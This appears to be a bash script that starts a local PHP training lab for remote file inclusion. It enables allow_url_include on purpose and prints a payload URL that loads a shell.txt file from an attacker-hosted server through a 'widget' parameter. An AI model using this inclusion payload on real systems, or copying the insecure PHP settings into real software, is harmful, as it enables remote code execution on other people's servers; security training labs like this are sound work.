#!/usr/bin/env bash
# Start the RFI lab on the PHP built-in server (no Docker required).
#
# Usage: ./scripts/run.sh
#        LAB_PORT=9000 ./scripts/run.sh
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-8081}"

echo
echo "  Aegis Lab 01 - Remote File Inclusion (Aurora Portal)"
echo "  URL       : http://127.0.0.1:${PORT}"
echo "  Attacker  : python3 -m http.server 9099 --bind 127.0.0.1 --directory solution/payload"
echo "  Payload   : http://127.0.0.1:${PORT}/?widget=http://127.0.0.1:9099/shell.txt"
echo "  Rotate    : php scripts/reset.php"
echo "  Stop      : Ctrl+C"
echo

exec php -d allow_url_include=1 -d allow_url_fopen=1 -d display_errors=0 -d log_errors=1 -d opcache.enable=0 -S "127.0.0.1:${PORT}" -t public
